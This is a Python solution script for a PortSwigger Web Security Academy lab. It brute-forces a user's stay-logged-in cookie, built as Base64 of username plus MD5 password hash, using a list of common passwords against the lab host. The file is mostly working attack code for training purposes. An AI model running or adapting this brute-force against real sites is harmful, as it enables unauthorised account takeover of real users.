"""
Lab: PortSwigger Web Security Academy - Brute-forcing a stay-logged-in cookie
Tool: Python (requests)
Description: Automates brute-forcing the Base64-encoded `username:md5(password)` stay-logged-in cookie to bypass authentication and access the victim's account.

Usage:
1. Replace <YOUR-LAB-ID> and <YOUR-SESSION-COOKIE> with your active lab values.
2. Run: python3 PortSwigger_Lab_Brute-forcing_a_stay-logged-in_cookie.py
"""

import requests
import hashlib
import base64
import sys

def main():
    # Configuration - Replace these values with your lab-specific data
    LAB_ID = "<YOUR-LAB-ID>"  # e.g., "0a430016035c75fc81c084d3002d0051"
    SESSION_COOKIE = "<YOUR-SESSION-COOKIE>"  # Your active session cookie
    TARGET_USERNAME = "carlos"  # Target username to brute-force

    # Common password list for brute-force attack
    # Source: RockYou top 100 passwords (truncated for brevity)
    COMMON_PASSWORDS = [
        "123456", "password", "12345678", "qwerty", "123456789", "12345", "1234",
        "111111", "1234567", "dragon", "123123", "baseball", "abc123", "football",
        "monkey", "letmein", "shadow", "master", "666666", "qwertyuiop", "123321",
        "mustang", "1234567890", "michael", "654321", "superman", "1qaz2wsx", "7777777",
        "121212", "000000", "qazwsx", "123qwe", "killer", "trustno1", "jordan", "jennifer",
        "zxcvbnm", "asdfgh", "hunter", "buster", "soccer", "harley", "batman", "andrew",
        "tigger", "sunshine", "iloveyou", "2000", "charlie", "robert", "thomas", "hockey",
        "ranger", "daniel", "starwars", "klaster", "112233", "george", "computer", "michelle",
        "jessica", "pepper", "1111", "zxcvbn", "555555", "11111111", "131313", "freedom",
        "777777", "pass", "maggie", "159753", "aaaaaa", "ginger", "princess", "joshua",
        "cheese", "amanda", "summer", "love", "ashley", "nicole", "chelsea", "biteme",
        "matthew", "access", "yankees", "987654321", "dallas", "austin", "thunder", "taylor",
        "matrix", "mobilemail", "mom", "monitor", "monitoring", "montana", "moon", "moscow"
    ]

    # HTTP headers mimicking a standard browser request
    REQUEST_HEADERS = {
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
        "Accept-Encoding": "gzip, deflate, br, zstd",
        "Sec-GPC": "1",
        "Connection": "keep-alive",
        "Referer": f"https://{LAB_ID}.web-security-academy.net/login",
        "Upgrade-Insecure-Requests": "1",
        "Sec-Fetch-Dest": "document",
        "Sec-Fetch-Mode": "navigate",
        "Sec-Fetch-Site": "same-origin",
        "Sec-Fetch-User": "?1",
        "Priority": "u=0, i"
    }

    TARGET_URL = f"https://{LAB_ID}.web-security-academy.net/my-account"

    print(f"[*] Starting brute-force attack against {TARGET_USERNAME}'s account...")
    print(f"[*] Target URL: {TARGET_URL}")

    for password in COMMON_PASSWORDS:
        try:
            # 1. Generate MD5 hash of the password
            password_hash = hashlib.md5(password.encode()).hexdigest()

            # 2. Create authentication string in format "username:md5_hash"
            auth_string = f"{TARGET_USERNAME}:{password_hash}"

            # 3. Base64 encode the authentication string
            encoded_auth = base64.b64encode(auth_string.encode()).decode()

            # 4. Prepare cookies with both session and stay-logged-in
            cookies = {
                "session": SESSION_COOKIE,
                "stay-logged-in": encoded_auth
            }

            # 5. Send request without following redirects to analyze response
            response = requests.get(
                TARGET_URL,
                headers=REQUEST_HEADERS,
                cookies=cookies,
                allow_redirects=False,
                timeout=10
            )

            # 6. Analyze response status codes
            if response.status_code == 200:
                print(f"\n[+] SUCCESS! Valid password found: {password}")
                print(f"[+] Stay-logged-in cookie: stay-logged-in={encoded_auth}")
                print(f"[+] You can now access the account at: {TARGET_URL}")
                return True
            elif response.status_code == 302:
                print(f"[-] Incorrect password: {password} (302 redirect)", end="\r")
            else:
                print(f"[?] Unexpected status {response.status_code} for password: {password}", end="\r")

        except requests.RequestException as e:
            print(f"\n[!] Request failed: {str(e)}")
            continue

    print("\n[-] FAILURE: No valid password found in the provided list")
    print("[-] Consider expanding the password list or trying different techniques")
    return False

if __name__ == "__main__":
    try:
        success = main()
        sys.exit(0 if success else 1)
    except KeyboardInterrupt:
        print("\n[!] Attack interrupted by user")
        sys.exit(1)
